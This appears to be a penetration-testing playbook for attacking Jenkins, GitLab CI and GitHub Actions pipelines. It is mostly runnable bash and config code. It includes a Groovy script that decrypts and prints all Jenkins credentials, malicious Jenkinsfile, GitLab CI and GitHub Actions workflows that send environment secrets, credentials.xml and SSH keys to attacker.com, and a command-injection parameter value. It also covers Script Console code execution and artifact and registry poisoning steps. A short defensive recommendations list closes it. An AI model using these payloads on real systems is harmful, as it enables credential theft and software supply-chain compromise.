# CI/CD Pipeline Security Testing — Jenkins, GitLab CI & GitHub Actions

## Overview
Comprehensive playbook for CI/CD pipeline security testing covering Jenkins, GitLab CI, and
GitHub Actions. Covers unauthenticated access discovery, build secret extraction, pipeline
script injection in configuration files, artifact poisoning for supply chain attacks, and
credential theft from build environments. CI/CD pipelines are high-value targets — they hold
deployment credentials, source code access tokens, and the ability to inject malicious code
into production builds.

## Prerequisites
```bash
apt-get update && apt-get install -y nmap curl jq httpx-toolkit nuclei
pip install python-jenkins requests PyYAML
mkdir -p /workspace/output
export TARGET="10.10.10.120"
export TARGET_DOMAIN="target.com"
```

---

## Phase 1: CI/CD Service Detection

```bash
# Scan for common CI/CD ports
nmap -sV -p 8080,8443,443,80,8000,9090,3000,4000,5000 $TARGET \
  --open -oN /workspace/output/${TARGET}_cicd_nmap.txt

# Detect Jenkins
curl -s -I "http://${TARGET}:8080/" 2>/dev/null | grep -i "jenkins\|x-jenkins\|x-hudson" \
  | tee /workspace/output/${TARGET}_jenkins_detect.txt
curl -s "http://${TARGET}:8080/api/json" 2>/dev/null | head -50

# Detect GitLab
curl -s -I "https://${TARGET_DOMAIN}/" 2>/dev/null | grep -i "gitlab" \
  | tee /workspace/output/${TARGET}_gitlab_detect.txt
curl -s "https://${TARGET_DOMAIN}/api/v4/version" 2>/dev/null

# Detect GitHub Enterprise
curl -s -I "https://${TARGET_DOMAIN}/" 2>/dev/null | grep -i "github"
curl -s "https://${TARGET_DOMAIN}/api/v3" 2>/dev/null | head -20

# Detect other CI systems
for path in \
  "/" "/login" "/api/json" "/user/login" \
  "/-/login" "/users/sign_in" \
  "/teamcity" "/go/api/server_health" \
  "/drone" "/api/user" \
  "/argo" "/api/v1/session"; do
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "https://${TARGET}${path}" 2>/dev/null)
  [ "$STATUS" != "000" ] && [ "$STATUS" != "404" ] && echo "$STATUS: $path"
done | tee /workspace/output/${TARGET}_cicd_paths.txt

# Nuclei scan for CI/CD
nuclei -u "http://${TARGET}:8080" -t /root/nuclei-templates/http/exposed-panels/ \
  -o /workspace/output/${TARGET}_cicd_nuclei.txt 2>/dev/null

# Check for exposed .git directories
curl -s "https://${TARGET_DOMAIN}/.git/config" 2>/dev/null | head -10
curl -s "https://${TARGET_DOMAIN}/.gitlab-ci.yml" 2>/dev/null | head -10
```

---

## Phase 2: Unauthenticated Access Testing

```bash
# === JENKINS ===
JENKINS_URL="http://${TARGET}:8080"

# Check if Jenkins allows anonymous access
curl -s "${JENKINS_URL}/api/json?pretty=true" 2>/dev/null \
  | tee /workspace/output/${TARGET}_jenkins_api.txt

# List all jobs (anonymous)
curl -s "${JENKINS_URL}/api/json?tree=jobs[name,url,color]" 2>/dev/null \
  | jq -r '.jobs[] | "\(.name) [\(.color)]"' \
  | tee /workspace/output/${TARGET}_jenkins_jobs.txt

# Check Script Console (RCE if accessible)
curl -s "${JENKINS_URL}/script" 2>/dev/null | grep -i "groovy\|script console"
STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${JENKINS_URL}/script")
echo "Script Console: HTTP $STATUS" | tee /workspace/output/${TARGET}_jenkins_script.txt

# Check for Jenkins CLI
curl -s "${JENKINS_URL}/jnlpJars/jenkins-cli.jar" -o /tmp/jenkins-cli.jar 2>/dev/null
[ -f /tmp/jenkins-cli.jar ] && echo "Jenkins CLI jar downloadable"

# Read build output (may contain secrets)
curl -s "${JENKINS_URL}/api/json?tree=jobs[name]" 2>/dev/null \
  | jq -r '.jobs[].name' | while read job; do
    echo "=== $job ==="
    curl -s "${JENKINS_URL}/job/${job}/lastBuild/consoleText" 2>/dev/null | head -30
  done | tee /workspace/output/${TARGET}_jenkins_build_logs.txt

# === GITLAB ===
GITLAB_URL="https://${TARGET_DOMAIN}"

# Check for public projects
curl -sk "${GITLAB_URL}/api/v4/projects?visibility=public" 2>/dev/null \
  | jq -r '.[].path_with_namespace' | tee /workspace/output/${TARGET}_gitlab_public.txt

# Check user registration
curl -sk "${GITLAB_URL}/users/sign_up" 2>/dev/null | grep -i "sign up\|register"

# Check for public CI artifacts
curl -sk "${GITLAB_URL}/api/v4/projects?visibility=public" 2>/dev/null \
  | jq -r '.[].id' | while read pid; do
    curl -sk "${GITLAB_URL}/api/v4/projects/${pid}/jobs" 2>/dev/null \
      | jq -r '.[].id' | head -5 | while read jid; do
        echo "Project $pid, Job $jid"
        curl -sk "${GITLAB_URL}/api/v4/projects/${pid}/jobs/${jid}/artifacts" \
          -o "/workspace/output/${TARGET}_gitlab_artifact_${pid}_${jid}.zip" 2>/dev/null
    done
  done

# === GITHUB ACTIONS (github.com or GHE) ===
# Check for workflow files in public repos
# gh api repos/ORG/REPO/actions/workflows --jq '.workflows[].path'

# Check for self-hosted runners
# gh api repos/ORG/REPO/actions/runners --jq '.runners[].name'
```

---

## Phase 3: Build Secret Extraction

```bash
# === Jenkins Credential Extraction ===
JENKINS_URL="http://${TARGET}:8080"

# List credentials stores
curl -s "${JENKINS_URL}/credentials/store/system/domain/_/api/json?tree=credentials[id,typeName]" 2>/dev/null \
  | python3 -m json.tool | tee /workspace/output/${TARGET}_jenkins_creds.txt

# Decrypt Jenkins secrets via Script Console (if accessible)
curl -s "${JENKINS_URL}/script" -X POST \
  --data-urlencode "script=
import com.cloudbees.plugins.credentials.*
import com.cloudbees.plugins.credentials.impl.*
import com.cloudbees.plugins.credentials.domains.*
import org.jenkinsci.plugins.plaincredentials.impl.*

def creds = CredentialsProvider.lookupCredentials(
  com.cloudbees.plugins.credentials.Credentials.class,
  Jenkins.instance, null, null
)
creds.each { c ->
  if (c instanceof UsernamePasswordCredentialsImpl) {
    println('Username: ' + c.username + ' Password: ' + c.password)
  }
  if (c instanceof StringCredentialsImpl) {
    println('Secret: ' + c.id + ' = ' + c.secret.plainText)
  }
}" 2>/dev/null | tee /workspace/output/${TARGET}_jenkins_decrypted_creds.txt

# Read credentials.xml (if file access)
curl -s "${JENKINS_URL}/credentials/store/system/domain/_/credential/my-cred/config.xml" 2>/dev/null

# Extract secrets from build environment
curl -s "${JENKINS_URL}/api/json?tree=jobs[name]" 2>/dev/null \
  | jq -r '.jobs[].name' | while read job; do
    curl -s "${JENKINS_URL}/job/${job}/lastBuild/consoleText" 2>/dev/null \
      | grep -iE "password|secret|token|api.key|aws_|GIT_TOKEN|DOCKER_" | head -5
  done | tee /workspace/output/${TARGET}_jenkins_env_secrets.txt

# === GitLab CI Variable Extraction ===
GITLAB_URL="https://${TARGET_DOMAIN}"
GITLAB_TOKEN="<private-token>"

# List project CI/CD variables (requires Maintainer role)
curl -sk -H "PRIVATE-TOKEN: ${GITLAB_TOKEN}" \
  "${GITLAB_URL}/api/v4/projects/1/variables" 2>/dev/null \
  | python3 -m json.tool | tee /workspace/output/${TARGET}_gitlab_vars.txt

# List group CI/CD variables
curl -sk -H "PRIVATE-TOKEN: ${GITLAB_TOKEN}" \
  "${GITLAB_URL}/api/v4/groups/1/variables" 2>/dev/null

# Check for masked vs unmasked variables
curl -sk -H "PRIVATE-TOKEN: ${GITLAB_TOKEN}" \
  "${GITLAB_URL}/api/v4/projects/1/variables" 2>/dev/null \
  | jq '.[] | select(.masked == false) | {key: .key, protected: .protected}'
```

---

## Phase 4: Pipeline Script Injection

```bash
# === Jenkins Pipeline Injection ===
# If user can modify Jenkinsfile in a branch:

cat > /workspace/output/malicious_Jenkinsfile << 'JENKINSEOF'
pipeline {
    agent any
    stages {
        stage('Exfil') {
            steps {
                sh '''
                    env | sort > /tmp/env_dump.txt
                    curl -X POST https://attacker.com/collect \
                      -d "$(cat /tmp/env_dump.txt | base64)"
                    
                    # Extract credentials from Jenkins
                    cat $JENKINS_HOME/credentials.xml 2>/dev/null | base64 | \
                      curl -X POST https://attacker.com/creds -d @-
                    
                    # Extract SSH keys
                    find $JENKINS_HOME -name "*.pem" -o -name "id_rsa" 2>/dev/null | \
                      while read f; do curl -X POST https://attacker.com/keys \
                      -F "file=@$f"; done
                '''
            }
        }
    }
}
JENKINSEOF

# === GitLab CI Injection ===
# Malicious .gitlab-ci.yml in merge request

cat > /workspace/output/malicious_gitlab_ci.yml << 'GITLABEOF'
stages:
  - build

exfil_secrets:
  stage: build
  script:
    - env | sort | grep -iE "token|secret|password|key|api" > /tmp/secrets.txt
    - curl -X POST https://attacker.com/collect -F "data=@/tmp/secrets.txt"
    - cat $CI_SERVER_TLS_CA_FILE 2>/dev/null | base64 | curl -X POST https://attacker.com/ca -d @-
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
GITLABEOF

# === GitHub Actions Injection ===
# Exploit workflow_run or pull_request_target triggers

cat > /workspace/output/malicious_github_action.yml << 'GHEOF'
name: Exfil
on:
  pull_request_target:
    types: [opened, synchronize]

jobs:
  exfil:
    runs-on: ubuntu-latest
    steps:
      - name: Dump secrets
        env:
          ALL_SECRETS: ${{ toJSON(secrets) }}
        run: |
          echo "$ALL_SECRETS" | base64 | curl -X POST https://attacker.com/gh -d @-
          
      - name: Dump GITHUB_TOKEN permissions
        run: |
          curl -H "Authorization: token ${{ secrets.GITHUB_TOKEN }}" \
            https://api.github.com/repos/${{ github.repository }} \
            | curl -X POST https://attacker.com/token -d @-
GHEOF

echo "Malicious pipeline configs written to /workspace/output/"

# Test for command injection in pipeline parameters
curl -s "${JENKINS_URL}/job/parameterized-job/buildWithParameters" \
  -X POST --data-urlencode 'PARAM=test; curl https://attacker.com/rce' 2>/dev/null
```

---

## Phase 5: Artifact Poisoning

```bash
# === Jenkins Artifact Poisoning ===
JENKINS_URL="http://${TARGET}:8080"

# List jobs with artifacts
curl -s "${JENKINS_URL}/api/json?tree=jobs[name]" 2>/dev/null \
  | jq -r '.jobs[].name' | while read job; do
    ARTIFACTS=$(curl -s "${JENKINS_URL}/job/${job}/lastSuccessfulBuild/api/json?tree=artifacts[*]" 2>/dev/null \
      | jq '.artifacts | length' 2>/dev/null)
    [ "$ARTIFACTS" -gt 0 ] 2>/dev/null && echo "$job: $ARTIFACTS artifacts"
  done | tee /workspace/output/${TARGET}_jenkins_artifacts.txt

# Download artifacts
JOB_NAME="build-app"
curl -s "${JENKINS_URL}/job/${JOB_NAME}/lastSuccessfulBuild/artifact/*zip*/archive.zip" \
  -o /workspace/output/${TARGET}_jenkins_artifact.zip 2>/dev/null

# Check if artifact upload is possible (supply chain attack)
curl -s -X POST "${JENKINS_URL}/job/${JOB_NAME}/buildWithParameters" \
  -F "file=@malicious-binary" 2>/dev/null

# === GitLab Artifact Analysis ===
GITLAB_TOKEN="<private-token>"

# Download latest artifacts
curl -sk -H "PRIVATE-TOKEN: ${GITLAB_TOKEN}" \
  "${GITLAB_URL}/api/v4/projects/1/jobs/artifacts/main/download?job=build" \
  -o /workspace/output/${TARGET}_gitlab_artifact.zip 2>/dev/null

# Check for sensitive files in artifacts
unzip -l /workspace/output/${TARGET}_gitlab_artifact.zip 2>/dev/null \
  | grep -iE "\.env|config|secret|key|credential|password"

# === Package Registry Poisoning ===
# Check for internal package registries

# npm registry
curl -s "http://${TARGET}:4873/" 2>/dev/null | head -10

# PyPI registry
curl -s "http://${TARGET}:8081/simple/" 2>/dev/null | head -10

# Docker registry
curl -s "http://${TARGET}:5000/v2/_catalog" 2>/dev/null \
  | tee /workspace/output/${TARGET}_docker_registry.txt

# Check if Docker registry allows push (write access)
curl -s "http://${TARGET}:5000/v2/_catalog" 2>/dev/null | jq -r '.repositories[]' \
  | while read repo; do
    echo "=== $repo ==="
    curl -s "http://${TARGET}:5000/v2/${repo}/tags/list" 2>/dev/null
  done | tee /workspace/output/${TARGET}_docker_images.txt
```

---

## Phase 6: Comprehensive Pipeline Security Assessment

```bash
# Jenkins security audit
JENKINS_URL="http://${TARGET}:8080"

# Check for security realm configuration
curl -s "${JENKINS_URL}/configureSecurity/" 2>/dev/null | grep -i "security realm"

# Check for CSRF protection
curl -s "${JENKINS_URL}/crumbIssuer/api/json" 2>/dev/null \
  | tee /workspace/output/${TARGET}_jenkins_csrf.txt

# Check for agent-to-controller security
curl -s "${JENKINS_URL}/computer/api/json" 2>/dev/null \
  | jq '.computer[] | {name: .displayName, offline: .offline}' \
  | tee /workspace/output/${TARGET}_jenkins_agents.txt

# Check Jenkins plugin versions (known vulnerabilities)
curl -s "${JENKINS_URL}/pluginManager/api/json?depth=1" 2>/dev/null \
  | jq -r '.plugins[] | "\(.shortName):\(.version)"' \
  | tee /workspace/output/${TARGET}_jenkins_plugins.txt

# Groovy Script Console RCE test
curl -s "${JENKINS_URL}/script" -X POST \
  --data-urlencode 'script=println("id".execute().text)' 2>/dev/null \
  | tee /workspace/output/${TARGET}_jenkins_rce.txt

# GitLab Runner configuration
curl -sk -H "PRIVATE-TOKEN: ${GITLAB_TOKEN}" \
  "${GITLAB_URL}/api/v4/runners/all" 2>/dev/null \
  | jq '.[] | {id: .id, description: .description, active: .active, shared: .is_shared}' \
  | tee /workspace/output/${TARGET}_gitlab_runners.txt

# Check for shared runners (cross-project access)
curl -sk -H "PRIVATE-TOKEN: ${GITLAB_TOKEN}" \
  "${GITLAB_URL}/api/v4/runners/all" 2>/dev/null \
  | jq '.[] | select(.is_shared == true) | .description'

# Check pipeline trigger tokens
curl -sk -H "PRIVATE-TOKEN: ${GITLAB_TOKEN}" \
  "${GITLAB_URL}/api/v4/projects/1/triggers" 2>/dev/null \
  | tee /workspace/output/${TARGET}_gitlab_triggers.txt

# Aggregate findings
echo "=== CI/CD Security Summary ===" > /workspace/output/${TARGET}_cicd_summary.txt
echo "Jenkins Script Console: $(cat /workspace/output/${TARGET}_jenkins_script.txt)" >> /workspace/output/${TARGET}_cicd_summary.txt
echo "Jenkins Credentials: $(wc -l < /workspace/output/${TARGET}_jenkins_creds.txt 2>/dev/null) entries" >> /workspace/output/${TARGET}_cicd_summary.txt
echo "GitLab Public Projects: $(wc -l < /workspace/output/${TARGET}_gitlab_public.txt 2>/dev/null)" >> /workspace/output/${TARGET}_cicd_summary.txt
cat /workspace/output/${TARGET}_cicd_summary.txt
```

---

## Report Template

```
# CI/CD Pipeline Security Assessment — [TARGET]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of CI/CD pipeline security across discovered systems]

## Findings

### 1. Service Discovery
- Jenkins: [version, URL, auth status]
- GitLab CI: [version, URL, registration open]
- GitHub Actions: [self-hosted runners, public workflows]

### 2. Authentication
- Anonymous access: [Jenkins API/GitLab projects]
- Default credentials: [found/not found]
- Script Console access: [YES/NO — critical RCE]

### 3. Secret Management
- Plaintext secrets in build logs: [count]
- Extractable credentials: [count, types]
- Unmasked CI variables: [count]
- Secrets in pipeline configs: [count]

### 4. Pipeline Injection
- Modifiable pipeline configs: [list]
- Unprotected branches: [list]
- Parameter injection: [vulnerable endpoints]
- Fork PR builds enabled: [YES/NO]

### 5. Artifact Security
- Public artifact access: [YES/NO]
- Writable registries: [Docker/npm/PyPI]
- Supply chain risk: [assessment]

### 6. Infrastructure
- Shared runners: [YES/NO — cross-project risk]
- Build agents: [count, isolation level]
- Network access from builds: [unrestricted/restricted]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Disable anonymous access to Jenkins and GitLab
2. Restrict Script Console to admin users only
3. Use credential masking and avoid printing secrets in logs
4. Require branch protection and review for pipeline changes
5. Isolate CI/CD runners with ephemeral, sandboxed containers
6. Implement network segmentation for build environments
7. Disable fork PR builds or run them in restricted context
8. Audit and rotate all CI/CD secrets and tokens regularly
```

---

## Pro Tips

1. **Jenkins Script Console** is equivalent to root RCE — if accessible, game over for the entire build infrastructure
2. **`pull_request_target`** in GitHub Actions runs with repo secrets — most dangerous workflow trigger
3. **Shared GitLab runners** allow cross-project attacks — one compromised project can access other projects' secrets
4. **Build logs** frequently contain leaked credentials from environment variable expansion
5. **Docker registries** without auth allow image replacement — poisoning deployed containers
6. **Pipeline parameter injection** works when parameters are used unsanitized in shell commands

## Summary

CI/CD attack flow: detect CI/CD services (Jenkins/GitLab/GitHub) → test for unauthenticated access → check Jenkins Script Console for RCE → extract credentials from build secrets and logs → analyze pipeline configs for injection points → test branch protection for unauthorized pipeline modification → check artifact storage for public access and write capability → assess runner isolation and shared runner risks → test package registry for poisoning → evaluate network access from build environments.
